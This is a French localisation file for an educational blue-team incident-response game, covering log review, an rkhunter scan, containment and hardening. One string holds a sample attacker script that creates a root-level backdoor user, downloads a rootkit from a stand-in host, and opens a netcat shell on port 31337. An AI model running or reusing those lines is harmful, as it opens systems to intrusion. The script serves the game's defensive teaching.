### Équipe Bleue - Textes des chapitres

chapter-blue-team-detection = Détection
    .summary = Détecter les activités suspectes en utilisant les journaux système et les outils de surveillance.

chapter-blue-team-investigation = Investigation
    .summary = Utiliser rkhunter pour enquêter sur le système à la recherche de rootkits et de logiciels malveillants.

chapter-blue-team-containment = Containment
    .summary = Contenir la menace en isolant le système compromis.

chapter-blue-team-hardening = Hardening
    .summary = Renforcer le système contre les futures attaques.

## Chapitre 1 : Détection

blue-team-detection-welcome-txt = 
  =================================================================================
  OPÉRATION ÉQUIPE BLEUE - DÉTECTION D'INCIDENTS
  =================================================================================
  
  Mission : Surveiller le système pour détecter des activités suspectes et identifier
  les menaces potentielles.
  
  Votre objectif :
  - Examiner les journaux système pour détecter des activités suspectes
  - Identifier les sources des attaques potentielles
  - Documenter vos découvertes
  
  Outils disponibles : cat, less, grep, journalctl
  
  Commencez par examiner les journaux : cat /var/log/auth.log
  
  =================================================================================

blue-team-auth-log = 
  Jan 15 10:00:00 blueshield sshd[1234]: Failed password for root from 198.51.100.5 port 12345 ssh2
  Jan 15 10:01:00 blueshield sshd[1234]: Failed password for admin from 198.51.100.5 port 12346 ssh2
  Jan 15 10:02:00 blueshield sshd[1234]: Failed password for user from 198.51.100.5 port 12347 ssh2
  Jan 15 10:05:00 blueshield sshd[1235]: Accepted password for hacker from 198.51.100.5 port 12348 ssh2
  Jan 15 10:05:01 blueshield su[1236]: Session opened for user hacker by (uid=0)

blue-team-syslog = 
  Jan 15 10:06:00 blueshield systemd[1]: Started suspicious service
  Jan 15 10:06:01 blueshield cron[1237]: (hacker) CMD (/tmp/.malicious_script.sh)

blue-team-incident-log-md = 
  # Journal des incidents
  
  ## Activités suspectes détectées
  - Tentatives de connexion SSH répétées depuis 198.51.100.5
  - Connexion réussie pour l'utilisateur 'hacker' depuis 198.51.100.5
  - Exécution de script suspect : /tmp/.malicious_script.sh
  - Service suspect démarré
  
  ## Actions recommandées
  - Bloquer l'adresse IP 198.51.100.5
  - Investiger le compte 'hacker'
  - Analyser le script /tmp/.malicious_script.sh

## Chapitre 2 : Investigation

blue-team-investigation-welcome-txt = 
  =================================================================================
  ÉQUIPE BLEUE - INVESTIGATION
  =================================================================================
  
  Vous avez détecté des activités suspectes. Maintenant, utilisez rkhunter pour
  investiguer le système.
  
  Votre objectif :
  - Exécuter une analyse complète avec rkhunter
  - Analyser les résultats
  - Identifier les menaces potentielles
  
  Commande : rkhunter --check
  
  =================================================================================

blue-team-scan-results-md = 
  # Résultats de l'analyse rkhunter
  
  ## Résumé
  - Avertissements : 5
  - Suspects : 0
  - OK : 0
  
  ## Résultats détaillés
  
  ### Avertissements
  1. Connexion root SSH autorisée
  2. Processus suspect : /tmp/.malicious_script.sh
  3. Fichier suspect : /tmp/.hacker
  4. Compte utilisateur suspect : hacker
  5. Port suspect ouvert : 31337

blue-team-hacker-file = 
  This file was created by an attacker.
  It contains malicious payloads.
  DO NOT EXECUTE.

blue-team-malicious-script = 
  #!/bin/bash
  # Malicious script installed by attacker
  
  # Create backdoor user
  useradd -ou 0 -g 0 hacker
  
  # Install rootkit
  wget http://malicious.server/rootkit.tar.gz
  tar -xzf rootkit.tar.gz
  
  # Open backdoor port
  nc -lvp 31337 -e /bin/bash

## Chapitre 3 : Containment

blue-team-containment-welcome-txt = 
  =================================================================================
  ÉQUIPE BLEUE - CONTAINMENT
  =================================================================================
  
  Vous avez identifié une compromission. Maintenant, vous devez contenir la
  menace.
  
  Votre objectif :
  - Isoler le système compromis
  - Supprimer les menaces identifiées
  - Vérifier la sécurité du système
  
  Outils disponibles : ufw, fail2ban, userdel, rm
  
  =================================================================================

blue-team-containment-steps-md = 
  # Étapes de containment
  
  ## Actions effectuées
  - Bloqué l'adresse IP 198.51.100.5 avec ufw
  - Supprimé le compte utilisateur 'hacker'
  - Supprimé les fichiers malveillants
  - Fermé le port 31337
  
  ## Vérifications
  - Vérifier que l'adresse IP est bloquée
  - Vérifier que le compte 'hacker' n'existe plus
  - Vérifier que les fichiers malveillants sont supprimés
  - Vérifier que le port 31337 est fermé

## Chapitre 4 : Hardening

blue-team-hardening-welcome-txt = 
  =================================================================================
  ÉQUIPE BLEUE - HARDENING
  =================================================================================
  
  La menace a été contenue. Maintenant, vous devez renforcer le système pour
  prévenir de futures attaques.
  
  Votre objectif :
  - Mettre à jour les paquets
  - Configurer les pare-feux
  - Appliquer les bonnes pratiques de sécurité
  
  Outils disponibles : apt, ufw, fail2ban
  
  =================================================================================

blue-team-hardening-report-md = 
  # Rapport de renforcement
  
  ## Mises à jour effectuées
  - nginx : 1.18.0-6
  - openssh-server : 8.9p1-3
  
  ## Configuration de sécurité
  - Pare-feu activé (ufw)
  - Règles de pare-feu configurées
  - fail2ban activé
  - Connexion root SSH désactivée
  
  ## Recommandations
  - Audits de sécurité réguliers
  - Mises à jour automatiques
  - Surveillance continue

## Débriefings

blue-team-detection-debrief = 
  Well done! You have detected suspicious activity.
  
  Key findings:
  - Multiple failed SSH login attempts from 198.51.100.5
  - Successful login for 'hacker' user from 198.51.100.5
  - Suspicious cron job detected
  - Suspicious service started
  
  Next: Use rkhunter to investigate the system.

blue-team-investigation-debrief = 
  Excellent work! You have identified multiple threats.
  
  Key findings:
  - Root SSH login enabled
  - Malicious process running
  - Malicious files present
  - Suspicious user account
  - Backdoor port open
  
  Next: Contain the threat by isolating the system.

blue-team-containment-debrief = 
  Great job! You have contained the threat.
  
  Key actions:
  - Blocked malicious IP address
  - Removed malicious user account
  - Deleted malicious files
  - Closed backdoor port
  
  Next: Harden the system against future attacks.

blue-team-hardening-debrief = 
  Congratulations! You have completed the Blue Team story.
  
  Summary:
  - Detected suspicious activity in logs
  - Investigated the system with rkhunter
  - Contained the threat
  - Hardened the system
  
  You have demonstrated the complete incident response process in a safe,
  educational environment.

## Étapes et indices (traductions des textes du moteur)

blue-team-detection = Détection
    .summary = Relire les journaux système pour détecter une activité suspecte. Identifier les incidents de sécurité potentiels à partir des entrées de journal.

blue-team-detection-welcome =
  Vous êtes l'analyste sécurité. Votre première mission est de surveiller
  le système pour détecter une activité suspecte.

  Relisez les journaux de /var/log/ pour identifier :
  - les tentatives de connexion échouées
  - les accès non autorisés qui ont réussi
  - les processus suspects
  - l'activité réseau inhabituelle

  Documentez toutes vos découvertes suspectes dans incident-log.md

blue-team-detection-hint-1 = Consultez les journaux d'authentification : cat /var/log/auth.log
blue-team-detection-hint-2 = Consultez les journaux système : cat /var/log/syslog
blue-team-detection-hint-3 = Cherchez des motifs précis : grep "Failed password" /var/log/auth.log

blue-team-detection-step-welcome = Bienvenue dans la phase de détection
blue-team-detection-step-check-logs = Consulter les journaux système pour une activité suspecte
blue-team-detection-step-identify-threats = Identifier les menaces potentielles dans les journaux
blue-team-detection-step-document = Documenter vos découvertes dans incident-log.md
blue-team-detection-step-end = Détection terminée

blue-team-detection-step-welcome-ok = Phase de détection commencée.
blue-team-detection-step-check-logs-ok = Vous avez consulté les journaux système.
blue-team-detection-step-identify-threats-ok = Vous avez identifié des menaces.
blue-team-detection-step-document-ok = Vous avez documenté vos découvertes.
blue-team-detection-step-end-ok = Détection terminée !

blue-team-investigation = Investigation
    .summary = Utilisez rkhunter pour investiguer le système à la recherche de rootkits, de logiciels malveillants et d'autres indicateurs de compromission.

blue-team-investigation-welcome =
  Vous êtes dans la phase d'investigation. Utilisez rkhunter pour réaliser
  un scan complet du système à la recherche d'indicateurs de compromission.

  Étapes :
  1. Lancez rkhunter en root : sudo rkhunter --check
  2. Relisez les résultats du scan
  3. Investiguez les avertissements et les découvertes suspectes
  4. Documentez votre investigation dans scan-results.md

blue-team-investigation-hint-1 = Lancez le scan rkhunter : sudo rkhunter --check
blue-team-investigation-hint-2 = Cherchez des fichiers suspects : ls -la /tmp/
blue-team-investigation-hint-3 = Cherchez des utilisateurs suspects : grep hacker /etc/passwd

blue-team-investigation-step-welcome = Bienvenue dans la phase d'investigation
blue-team-investigation-step-run-scan = Lancer le scan rkhunter
blue-team-investigation-step-analyze-results = Analyser les résultats du scan
blue-team-investigation-step-document = Documenter les résultats de l'investigation
blue-team-investigation-step-end = Investigation terminée

blue-team-investigation-step-welcome-ok = Phase d'investigation commencée.
blue-team-investigation-step-run-scan-ok = Vous avez lancé le scan rkhunter.
blue-team-investigation-step-analyze-results-ok = Vous avez analysé les résultats.
blue-team-investigation-step-document-ok = Vous avez documenté vos découvertes.
blue-team-investigation-step-end-ok = Investigation terminée !

blue-team-containment = Confinement
    .summary = Confiner la menace en isolant le système compromis, en supprimant l'accès de l'attaquant et en arrêtant les processus malveillants.

blue-team-containment-welcome =
  Vous êtes dans la phase de confinement. Votre objectif est d'arrêter
  l'attaque et d'éviter d'autres dommages au système.

  Étapes :
  1. Activez le pare-feu : sudo ufw enable
  2. Bloquez l'IP de l'attaquant : sudo ufw deny from 198.51.100.5
  3. Activez fail2ban : sudo systemctl enable --now fail2ban
  4. Supprimez le compte hacker : sudo userdel hacker
  5. Supprimez les fichiers suspects de /tmp/
  6. Documentez vos actions de confinement

blue-team-containment-hint-1 = Activez le pare-feu : sudo ufw enable
blue-team-containment-hint-2 = Bloquez l'IP de l'attaquant : sudo ufw deny from 198.51.100.5
blue-team-containment-hint-3 = Activez fail2ban : sudo systemctl enable --now fail2ban
blue-team-containment-hint-4 = Supprimez le compte hacker : sudo userdel hacker

blue-team-containment-step-welcome = Bienvenue dans la phase de confinement
blue-team-containment-step-isolate = Isoler le système compromis
blue-team-containment-step-remove-threats = Supprimer l'accès de l'attaquant et les fichiers malveillants
blue-team-containment-step-verify = Vérifier que le système est confiné
blue-team-containment-step-document = Documenter les actions de confinement
blue-team-containment-step-end = Confinement terminé

blue-team-containment-step-welcome-ok = Phase de confinement commencée.
blue-team-containment-step-isolate-ok = Vous avez isolé le système.
blue-team-containment-step-remove-threats-ok = Vous avez supprimé les menaces.
blue-team-containment-step-verify-ok = Vous avez vérifié le confinement.
blue-team-containment-step-document-ok = Vous avez documenté vos actions.
blue-team-containment-step-end-ok = Confinement terminé !

blue-team-hardening = Durcissement
    .summary = Durcissez le système en mettant à jour les paquets, en configurant des réglages sûrs et en vérifiant que le système est protégé contre les attaques futures.

blue-team-hardening-welcome =
  Vous êtes dans la phase de durcissement. Votre objectif est de sécuriser
  le système contre les attaques futures.

  Étapes :
  1. Mettez à jour tous les paquets : sudo apt update && sudo apt upgrade
  2. Configurez SSH pour désactiver la connexion root
  3. Configurez le pare-feu pour n'autoriser que les ports nécessaires
  4. Activez fail2ban pour protéger SSH
  5. Relancez rkhunter pour vérifier que le système est propre
  6. Documentez vos étapes de durcissement

blue-team-hardening-hint-1 = Mettez à jour les paquets : sudo apt update && sudo apt upgrade
blue-team-hardening-hint-2 = Configurez SSH : sudo nano /etc/ssh/sshd_config
blue-team-hardening-hint-3 = Configurez le pare-feu : sudo ufw allow 22,80,443
blue-team-hardening-hint-4 = Lancez le scan final : sudo rkhunter --check

blue-team-hardening-step-welcome = Bienvenue dans la phase de durcissement
blue-team-hardening-step-update = Mettre à jour les paquets du système
blue-team-hardening-step-configure = Configurer les réglages de sécurité
blue-team-hardening-step-verify = Vérifier que le système est sécurisé
blue-team-hardening-step-document = Documenter les étapes de durcissement
blue-team-hardening-step-end = Durcissement terminé

blue-team-hardening-step-welcome-ok = Phase de durcissement commencée.
blue-team-hardening-step-update-ok = Vous avez mis à jour les paquets.
blue-team-hardening-step-configure-ok = Vous avez configuré les réglages de sécurité.
blue-team-hardening-step-verify-ok = Vous avez vérifié que le système est sécurisé.
blue-team-hardening-step-document-ok = Vous avez documenté vos étapes.
blue-team-hardening-step-end-ok = Durcissement terminé !
